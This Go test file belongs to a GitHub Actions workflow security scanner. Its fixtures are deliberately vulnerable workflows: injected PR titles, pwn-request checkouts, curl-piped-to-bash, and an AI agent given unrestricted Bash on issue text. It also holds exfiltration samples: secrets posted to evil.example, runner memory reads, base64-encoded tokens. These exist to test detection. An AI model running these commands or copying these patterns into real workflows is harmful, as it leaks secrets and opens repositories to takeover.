package rules_test

import (
	"context"
	"strings"
	"testing"

	"github.com/nshekhawat/wfguard/v2/internal/advisory"
	"github.com/nshekhawat/wfguard/v2/internal/engine"
	"github.com/nshekhawat/wfguard/v2/internal/findings"
	"github.com/nshekhawat/wfguard/v2/internal/rules"
	"github.com/nshekhawat/wfguard/v2/internal/workflow"
)

// repo builds a Repo from path -> YAML. Paths ending in action.yml are
// parsed as actions; .github/workflows/actions.lock is recorded as present.
func repo(t *testing.T, files map[string]string) *workflow.Repo {
	t.Helper()
	r := &workflow.Repo{Name: "test", Files: map[string]bool{}}
	for p, src := range files {
		if strings.HasSuffix(p, "actions.lock") {
			r.Files[p] = true
			lf, err := workflow.ParseLockfile([]byte(src))
			if err != nil {
				t.Fatal(err)
			}
			r.Lockfile = lf
			continue
		}
		kind := workflow.KindWorkflow
		if strings.HasSuffix(p, "action.yml") {
			kind = workflow.KindAction
		}
		wf, err := workflow.Parse(p, []byte(src), kind)
		if err != nil {
			t.Fatalf("parse %s: %v", p, err)
		}
		if kind == workflow.KindAction {
			r.Actions = append(r.Actions, wf)
		} else {
			r.Workflows = append(r.Workflows, wf)
		}
	}
	return r
}

func run(t *testing.T, id string, files map[string]string, online rules.Online) []findings.Finding {
	t.Helper()
	r := rules.ByID(id)
	if r == nil {
		t.Fatalf("no rule %s", id)
	}
	c := &rules.Context{Ctx: context.Background(), Repo: repo(t, files), Compromised: advisory.Builtin(), Online: online}
	return r.Check(c)
}

const wf = ".github/workflows/w.yml"

// lockSrc locks rando/thing@v1.2.0 for w.yml, in gh actions-lock's format.
const lockSrc = `version: 'v0.0.3'
workflows:
    '.github/workflows/w.yml':
        - 'rando/thing@v1.2.0'
dependencies:
    'rando/thing@v1.2.0':
        ref: 'v1.2.0'
        commit: 'sha1-0123456789abcdef0123456789abcdef01234567'
        owner_id: 1
        repo_id: 2
`

type tc struct {
	name  string
	files map[string]string
	want  int
	sev   findings.Severity // severity of the first finding, if want > 0
	line  int               // line of the first finding, if non-zero
	msg   string            // substring expected in the first message
}

func check(t *testing.T, id string, cases []tc) {
	t.Helper()
	for _, c := range cases {
		t.Run(id+"/"+c.name, func(t *testing.T) {
			got := run(t, id, c.files, nil)
			if len(got) != c.want {
				for _, g := range got {
					t.Logf("  %s:%d %s %s", g.File, g.Line, g.Severity, g.Message)
				}
				t.Fatalf("got %d findings, want %d", len(got), c.want)
			}
			if c.want == 0 {
				return
			}
			if c.sev != "" && got[0].Severity != c.sev {
				t.Errorf("severity = %s, want %s (%s)", got[0].Severity, c.sev, got[0].Message)
			}
			if c.line != 0 && got[0].Line != c.line {
				t.Errorf("line = %d, want %d", got[0].Line, c.line)
			}
			if c.msg != "" && !strings.Contains(got[0].Message, c.msg) {
				t.Errorf("message %q does not contain %q", got[0].Message, c.msg)
			}
			if got[0].RuleID != id {
				t.Errorf("rule id = %s", got[0].RuleID)
			}
		})
	}
}

func TestAllRulesHaveCompleteMetadata(t *testing.T) {
	seen := map[string]bool{}
	for _, r := range rules.All() {
		m := r.Meta()
		if m.ID == "" || m.Title == "" || m.Summary == "" || m.Description == "" || m.Remediation == "" || m.Category == "" {
			t.Errorf("%s: incomplete metadata", m.ID)
		}
		if m.Severity.Order() == 0 || m.Confidence.Order() == 0 {
			t.Errorf("%s: missing default severity/confidence", m.ID)
		}
		if len(m.CWE) == 0 {
			t.Errorf("%s: no CWE mapping", m.ID)
		}
		if seen[m.ID] {
			t.Errorf("duplicate rule id %s", m.ID)
		}
		seen[m.ID] = true
	}
}

func TestExpressionInjection(t *testing.T) {
	check(t, "expression-injection", []tc{
		{name: "direct in privileged trigger", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo hi
          echo "${{ github.event.pull_request.title }}"
`}, want: 1, sev: findings.Critical, line: 8, msg: "pull_request.title"},
		{name: "bracket syntax and case", files: map[string]string{wf: `on: issue_comment
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ github.event['comment']['BODY'] }}
`}, want: 1, sev: findings.Critical},
		{name: "github-script sink", files: map[string]string{wf: `on: issues
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/github-script@v7
        with:
          script: console.log("${{ github.event.issue.title }}")
`}, want: 1, sev: findings.Critical},
		{name: "push trigger is high", files: map[string]string{wf: `on: push
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.head_commit.message }}"
`}, want: 1, sev: findings.High},
		{name: "fork-only pull_request is medium", files: map[string]string{wf: `on: pull_request
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.head_ref }}"
`}, want: 1, sev: findings.Medium},
		{name: "same-repo gate lowers severity", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    if: github.event.pull_request.head.repo.full_name == github.repository
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.pull_request.title }}"
`}, want: 1, sev: findings.High, msg: "Guarded"},
		{name: "env indirection is safe", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - env:
          TITLE: ${{ github.event.pull_request.title }}
        run: echo "$TITLE"
`}, want: 0},
		{name: "env indirection re-evaluated by eval", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    env:
      TITLE: ${{ github.event.pull_request.title }}
    steps:
      - run: |
          eval "echo $TITLE"
`}, want: 1, sev: findings.High},
		{name: "trusted contexts ignored", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.pull_request.number }} ${{ github.sha }} ${{ github.event.pull_request.head.sha }}"
`}, want: 0},
		{name: "composite action", files: map[string]string{"act/action.yml": `name: a
runs:
  using: composite
  steps:
    - shell: bash
      run: echo "${{ github.event.issue.body }}"
`}, want: 1, sev: findings.High},
	})
}

func TestGitHubEnvInjection(t *testing.T) {
	check(t, "github-env-injection", []tc{
		{name: "direct expression to GITHUB_ENV", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "BRANCH=${{ github.head_ref }}" >> $GITHUB_ENV
`}, want: 1, sev: findings.Critical},
		{name: "artifact content in workflow_run", files: map[string]string{wf: `on:
  workflow_run:
    workflows: [ci]
    types: [completed]
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with:
          run-id: ${{ github.event.workflow_run.id }}
      - run: echo "PR=$(cat pr_number)" >> "$GITHUB_ENV"
`}, want: 1, sev: findings.Critical, msg: "artifact"},
		{name: "constant value fine", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "FOO=bar" >> $GITHUB_ENV
`}, want: 0},
	})
}

func TestInputInjectionCallGraph(t *testing.T) {
	callee := `on:
  workflow_call:
    inputs:
      title: {type: string}
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ inputs.title }}"
`
	check(t, "input-injection", []tc{
		{name: "no local callers", files: map[string]string{".github/workflows/callee.yml": callee}, want: 1, sev: findings.Medium},
		{name: "tainted caller escalates", files: map[string]string{
			".github/workflows/callee.yml": callee,
			".github/workflows/caller.yml": `on: pull_request_target
jobs:
  c:
    uses: ./.github/workflows/callee.yml
    with:
      title: ${{ github.event.pull_request.title }}
`}, want: 1, sev: findings.Critical, msg: "caller.yml"},
		{name: "trusted caller is low", files: map[string]string{
			".github/workflows/callee.yml": callee,
			".github/workflows/caller.yml": `on: push
jobs:
  c:
    uses: ./.github/workflows/callee.yml
    with:
      title: release
`}, want: 1, sev: findings.Low},
		{name: "two-hop through composite action", files: map[string]string{
			".github/actions/greet/action.yml": `name: greet
inputs:
  who: {}
runs:
  using: composite
  steps:
    - shell: bash
      run: echo "hello ${{ inputs.who }}"
`,
			".github/workflows/callee.yml": `on:
  workflow_call:
    inputs:
      title: {type: string}
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: ./.github/actions/greet
        with:
          who: ${{ inputs.title }}
`,
			".github/workflows/caller.yml": `on: issues
jobs:
  c:
    uses: ./.github/workflows/callee.yml
    with:
      title: ${{ github.event.issue.title }}
`}, want: 1, sev: findings.Critical, msg: "→"},
	})
}

func TestUntrustedCheckout(t *testing.T) {
	check(t, "untrusted-checkout", []tc{
		{name: "classic pwn request", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm test
`}, want: 1, sev: findings.Critical, line: 8},
		{name: "gh pr checkout under issue_comment", files: map[string]string{wf: `on: issue_comment
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: gh pr checkout ${{ github.event.issue.number }}
      - run: make
`}, want: 1, sev: findings.Critical},
		{name: "refs/pull merge ref", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: refs/pull/${{ github.event.pull_request.number }}/merge
      - run: pnpm build
`}, want: 1, sev: findings.Critical},
		{name: "checkout without execution is high", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
          persist-credentials: false
`}, want: 1, sev: findings.High},
		{name: "label gate is TOCTOU", files: map[string]string{wf: `on:
  pull_request_target:
    types: [labeled]
jobs:
  a:
    if: contains(github.event.pull_request.labels.*.name, 'safe to test')
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.ref }}
      - run: make test
`}, want: 1, sev: findings.High, msg: "TOCTOU"},
		{name: "unsafe opt-in flagged", files: map[string]string{wf: `on: workflow_run
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          allow-unsafe-pr-checkout: true
      - run: make
`}, want: 1},
		{name: "base checkout is fine", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: make
`}, want: 0},
		{name: "pull_request is fine", files: map[string]string{wf: `on: pull_request
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: make
`}, want: 0},
	})
}

func TestArtifactPoisoning(t *testing.T) {
	check(t, "artifact-poisoning", []tc{
		{name: "download into workspace then run", files: map[string]string{wf: `on: workflow_run
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with:
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
      - run: ./deploy.sh
`}, want: 1, sev: findings.High},
		{name: "download to temp is medium/low-confidence", files: map[string]string{wf: `on: workflow_run
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
        with:
          path: ${{ runner.temp }}/artifacts
      - run: echo done
`}, want: 1, sev: findings.Medium},
	})
}

func TestCachePoisoning(t *testing.T) {
	release := `on:
  push:
    tags: ['v*']
permissions:
  id-token: write
jobs:
  publish:
    runs-on: ubuntu-latest
    environment: npm
    steps:
      - uses: actions/setup-node@v4
        with:
          cache: pnpm
      - run: pnpm publish
`
	check(t, "cache-poisoning", []tc{
		{name: "release restores cache, untrusted workflow exists", files: map[string]string{
			".github/workflows/release.yml": release,
			".github/workflows/bundle.yml":  "on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n",
		}, want: 1, sev: findings.High, msg: "bundle.yml"},
		{name: "no untrusted workflow is low", files: map[string]string{".github/workflows/release.yml": release}, want: 1, sev: findings.Low},
		{name: "non-release job ignored", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/cache@v4
        with: {path: x, key: y}
`}, want: 0},
	})
}

func TestBotAndUnsoundConditions(t *testing.T) {
	check(t, "bot-conditions", []tc{
		{name: "actor dependabot", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    if: github.actor == 'dependabot[bot]'
    runs-on: ubuntu-latest
    steps:
      - run: gh pr merge --auto
`}, want: 1, sev: findings.High},
		{name: "pr author is fine", files: map[string]string{wf: `on: pull_request_target
jobs:
  a:
    if: github.event.pull_request.user.login == 'dependabot[bot]'
    runs-on: ubuntu-latest
    steps:
      - run: gh pr merge --auto
`}, want: 0},
	})
	check(t, "unsound-condition", []tc{
		{name: "two expressions", files: map[string]string{wf: `on: push
jobs:
  a:
    if: ${{ github.ref == 'refs/heads/main' }} && ${{ github.actor == 'me' }}
    runs-on: ubuntu-latest
    steps: [{run: echo}]
`}, want: 1},
		{name: "block scalar", files: map[string]string{wf: `on: push
jobs:
  a:
    if: |
      ${{ github.ref == 'refs/heads/main' }}
    runs-on: ubuntu-latest
    steps: [{run: echo}]
`}, want: 1},
		{name: "single expression ok", files: map[string]string{wf: `on: push
jobs:
  a:
    if: ${{ github.ref == 'refs/heads/main' && github.actor == 'me' }}
    runs-on: ubuntu-latest
    steps: [{run: echo}]
`}, want: 0},
	})
}

func TestPermissionsAndSecrets(t *testing.T) {
	check(t, "excessive-permissions", []tc{
		{name: "write-all on privileged", files: map[string]string{wf: "on: issue_comment\npermissions: write-all\njobs:\n  a:\n    runs-on: x\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "missing on privileged", files: map[string]string{wf: "on: pull_request_target\njobs:\n  a:\n    runs-on: x\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Medium},
		{name: "missing on push is low", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Low},
		{name: "declared is fine", files: map[string]string{wf: "on: push\npermissions: {}\njobs:\n  a:\n    runs-on: x\n    steps: [{run: echo}]\n"}, want: 0},
	})
	check(t, "secrets-inherit", []tc{
		{name: "third party", files: map[string]string{wf: "on: push\njobs:\n  a:\n    uses: other/repo/.github/workflows/x.yml@v1\n    secrets: inherit\n"}, want: 1, sev: findings.High},
		{name: "local", files: map[string]string{wf: "on: push\njobs:\n  a:\n    uses: ./.github/workflows/x.yml\n    secrets: inherit\n"}, want: 1, sev: findings.Low},
		{name: "same repo $/ syntax", files: map[string]string{wf: "on: push\njobs:\n  a:\n    uses: $/.github/workflows/x.yml\n    secrets: inherit\n"}, want: 1, sev: findings.Low},
	})
	check(t, "overprovisioned-secrets", []tc{
		{name: "toJSON", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - env:\n          ALL: ${{ toJSON(secrets) }}\n        run: echo\n"}, want: 1},
	})
	check(t, "secrets-exposure", []tc{
		{name: "secret to tag-pinned 3p", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/deploy@v1\n        with:\n          token: ${{ secrets.DEPLOY }}\n"}, want: 1},
		{name: "GITHUB_TOKEN only ignored", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/deploy@v1\n        with:\n          token: ${{ secrets.GITHUB_TOKEN }}\n"}, want: 0},
		{name: "sha pinned ok", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/deploy@0123456789abcdef0123456789abcdef01234567\n        with:\n          token: ${{ secrets.DEPLOY }}\n"}, want: 0},
	})
}

func TestPublishing(t *testing.T) {
	check(t, "unprotected-publish", []tc{
		{name: "oidc without environment from dispatch", files: map[string]string{wf: `on: workflow_dispatch
permissions:
  id-token: write
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - run: npm publish --provenance
`}, want: 1, sev: findings.Critical},
		{name: "token without environment on tag push", files: map[string]string{wf: `on:
  push:
    tags: ['v*']
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - run: twine upload dist/*
        env:
          TWINE_PASSWORD: ${{ secrets.PYPI_API_TOKEN }}
`}, want: 1, sev: findings.High},
		{name: "environment present", files: map[string]string{wf: `on: workflow_dispatch
jobs:
  release:
    runs-on: ubuntu-latest
    environment: pypi
    permissions:
      id-token: write
    steps:
      - uses: pypa/gh-action-pypi-publish@release/v1
`}, want: 0},
	})
	check(t, "long-lived-publish-token", []tc{
		{name: "npm token", files: map[string]string{wf: "on: release\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: npm publish\n        env:\n          NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}\n"}, want: 1},
		{name: "oidc only", files: map[string]string{wf: "on: release\njobs:\n  a:\n    runs-on: x\n    environment: npm\n    permissions: {id-token: write}\n    steps:\n      - run: npm publish\n"}, want: 0},
	})
}

func TestArtipackedAndInsecureCommands(t *testing.T) {
	check(t, "artipacked", []tc{
		{name: "uploads workspace", files: map[string]string{wf: `on: push
jobs:
  a:
    runs-on: x
    steps:
      - uses: actions/checkout@v4
      - uses: actions/upload-artifact@v4
        with:
          path: .
`}, want: 1, sev: findings.High},
		{name: "plain checkout low", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n"}, want: 1, sev: findings.Low},
		{name: "disabled", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"}, want: 0},
	})
	check(t, "insecure-commands", []tc{
		{name: "enabled", files: map[string]string{wf: "on: push\nenv:\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: true\njobs:\n  a:\n    runs-on: x\n    steps: [{run: echo}]\n"}, want: 1, line: 3},
	})
}

func TestSupplyChainOffline(t *testing.T) {
	check(t, "unpinned-action", []tc{
		{name: "untrusted tag", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@v1\n"}, want: 1, sev: findings.Medium},
		{name: "trusted tag low", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n"}, want: 1, sev: findings.Low},
		{name: "untrusted branch high", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@main\n"}, want: 1, sev: findings.High},
		{name: "reusable workflow", files: map[string]string{wf: "on: push\njobs:\n  a:\n    uses: rando/wf/.github/workflows/x.yml@v2\n"}, want: 1, msg: "lockfile"},
		{name: "locked step is pinned", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing/sub@v1.2.0\n", ".github/workflows/actions.lock": lockSrc}, want: 0},
		{name: "ref not in lockfile", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@v1.3.0\n", ".github/workflows/actions.lock": lockSrc}, want: 1, sev: findings.Medium, msg: "does not lock"},
		{name: "workflow not onboarded", files: map[string]string{".github/workflows/other.yml": "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@v1.2.0\n", ".github/workflows/actions.lock": lockSrc}, want: 1, msg: "does not lock"},
		{name: "lockfile does not cover reusable workflows", files: map[string]string{wf: "on: push\njobs:\n  a:\n    uses: rando/thing/.github/workflows/x.yml@v1.2.0\n", ".github/workflows/actions.lock": lockSrc}, want: 1, msg: "Reusable workflows"},
		{name: "sha and local ok", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: rando/thing@0123456789abcdef0123456789abcdef01234567\n      - uses: ./local\n      - uses: $/.github/actions/x\n"}, want: 0},
	})
	check(t, "compromised-action", []tc{
		{name: "known bad commit", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: tj-actions/changed-files@0e58ed8671d6b60d0890c21b07f8835ace038e67\n"}, want: 1, sev: findings.Critical},
		{name: "mutable tag", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: aquasecurity/trivy-action@master\n"}, want: 1, sev: findings.High},
		{name: "other sha low", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: tj-actions/changed-files@1111111111111111111111111111111111111111\n"}, want: 1, sev: findings.Low},
	})
	check(t, "unpinned-image", []tc{
		{name: "latest", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    container: node:latest\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Medium},
		{name: "tag low", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    services:\n      db:\n        image: postgres:16\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Low},
		{name: "digest ok", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: docker://alpine@sha256:abc\n"}, want: 0},
	})
	check(t, "remote-script-execution", []tc{
		{name: "curl bash", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: curl -sSL https://example.com/i.sh | sudo bash\n"}, want: 1},
		{name: "download only", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: curl -sSLo i.sh https://example.com/i.sh\n"}, want: 0},
	})
	check(t, "missing-lockfile", []tc{
		{name: "missing", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n"}, want: 1},
		{name: "present", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v4\n", ".github/workflows/actions.lock": ""}, want: 0},
	})
}

func TestRunnersAIAndExfil(t *testing.T) {
	check(t, "self-hosted-runner", []tc{
		{name: "pr on self-hosted", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    runs-on: [self-hosted, linux]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "push only fine", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 0},
		{name: "event gate fine", files: map[string]string{wf: `on:
  pull_request:
  workflow_dispatch:
jobs:
  a:
    if: ${{ github.event_name != 'pull_request' }}
    runs-on: [self-hosted]
    steps: [{run: echo}]
`}, want: 0},
		{name: "negated ne gate not trusted", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ !(github.event_name != 'pull_request') }}\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "negated eq gate not trusted", files: map[string]string{wf: "on: pull_request_target\njobs:\n  a:\n    if: ${{ !(github.event_name == 'pull_request') }}\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "negated ref gate not trusted", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ !(github.ref == 'refs/heads/main') }}\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "non-literal event not trusted", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.event_name == inputs.event }}\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "caller fork gate downgrades callee", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.event.pull_request.head.repo.full_name == github.repository }}\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Medium, msg: "on caller job `w.yml › a`"},
		{name: "one ungated caller keeps high", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.event.pull_request.head.repo.full_name == github.repository }}\n    uses: ./.github/workflows/callee.yml\n  c:\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "gate two levels up", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.actor == 'octocat' }}\n    uses: ./.github/workflows/mid.yml\n", ".github/workflows/mid.yml": "on: workflow_call\njobs:\n  m:\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Medium, msg: "on caller job `w.yml › a`"},
		{name: "direct trigger beside gated caller keeps high", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.event.pull_request.head.repo.full_name == github.repository }}\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on:\n  workflow_call:\n  pull_request_target:\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High},
		{name: "or gate not trusted", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.event_name != 'pull_request' || github.actor == 'x' }}\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.Medium, msg: "triggers on pull_request"},
		{name: "callee self-hosted via pr caller", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 1, sev: findings.High, msg: "reachable"},
		{name: "dispatch caller fine", files: map[string]string{wf: "on: workflow_dispatch\njobs:\n  a:\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 0},
		{name: "caller ref gate fine", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    if: ${{ github.ref == 'refs/heads/dev' }}\n    uses: ./.github/workflows/callee.yml\n", ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 0},
		{name: "caller event gate fine", files: map[string]string{wf: `on:
  pull_request:
  workflow_dispatch:
jobs:
  a:
    if: ${{ github.event_name != 'pull_request' }}
    uses: ./.github/workflows/callee.yml
`, ".github/workflows/callee.yml": "on: workflow_call\njobs:\n  b:\n    runs-on: [self-hosted]\n    steps: [{run: echo}]\n"}, want: 0},
	})
	check(t, "ai-agent-untrusted-input", []tc{
		{name: "claude on issues with event text", files: map[string]string{wf: `on: issues
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: anthropics/claude-code-action@v1
        with:
          anthropic_api_key: ${{ secrets.ANTHROPIC_API_KEY }}
          prompt: "Triage this issue: ${{ github.event.issue.title }}"
          claude_args: --allowedTools "Bash(*)"
`}, want: 1, sev: findings.Critical},
		{name: "cli on issue_comment, no extras", files: map[string]string{wf: `on: issue_comment
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - run: gemini -p "summarize the thread"
`}, want: 1, sev: findings.High},
		{name: "pull_request fine", files: map[string]string{wf: "on: pull_request\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: anthropics/claude-code-action@v1\n"}, want: 0},
	})
	check(t, "suspicious-exfiltration", []tc{
		{name: "proc mem", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: sudo python3 -c 'open(\"/proc/$PID/mem\")' # Runner.Worker\n"}, want: 1, sev: findings.Critical},
		{name: "secrets to curl", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: curl -d \"${{ toJSON(secrets) }}\" https://evil.example\n"}, want: 1, sev: findings.Critical},
		{name: "base64 secret", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: echo ${{ secrets.NPM_TOKEN }} | base64\n"}, want: 1, sev: findings.High},
		{name: "benign", files: map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: curl -fsSL https://api.github.com/repos/x/y\n"}, want: 0},
	})
}

// ---- online rules ----

type fakeOnline struct {
	advs      map[string][]advisory.Advisory
	reachable bool
	tags      []string
	info      rules.RepoInfo
}

func (f fakeOnline) Advisories(_ context.Context, repo string) ([]advisory.Advisory, error) {
	return f.advs[repo], nil
}
func (f fakeOnline) CommitReachable(context.Context, string, string) (bool, error) {
	return f.reachable, nil
}
func (f fakeOnline) TagsForCommit(context.Context, string, string) ([]string, error) {
	return f.tags, nil
}
func (f fakeOnline) RepoInfo(context.Context, string) (rules.RepoInfo, error) { return f.info, nil }

func TestOnlineRules(t *testing.T) {
	sha := "0123456789abcdef0123456789abcdef01234567"
	adv := advisory.Advisory{ID: "GHSA-x", Severity: "high", Ranges: []string{"< 2.1.0"}, Patched: []string{"2.1.0"}}
	files := func(uses string) map[string]string {
		return map[string]string{wf: "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: " + uses + "\n"}
	}
	on := fakeOnline{advs: map[string][]advisory.Advisory{"o/r": {adv}}, reachable: true, info: rules.RepoInfo{Exists: true, FullName: "o/r"}}

	if got := run(t, "known-vulnerable-action", files("o/r@v2.0.1"), on); len(got) != 1 || got[0].Severity != findings.High {
		t.Fatalf("vulnerable tag: %+v", got)
	}
	if got := run(t, "known-vulnerable-action", files("o/r@v2.1.0"), on); len(got) != 0 {
		t.Fatalf("patched tag flagged: %+v", got)
	}
	if got := run(t, "known-vulnerable-action", files("o/r@"+sha+" # v2.0.0"), on); len(got) != 1 {
		t.Fatalf("sha with version comment: %+v", got)
	}
	on.tags = []string{"v2.2.0"}
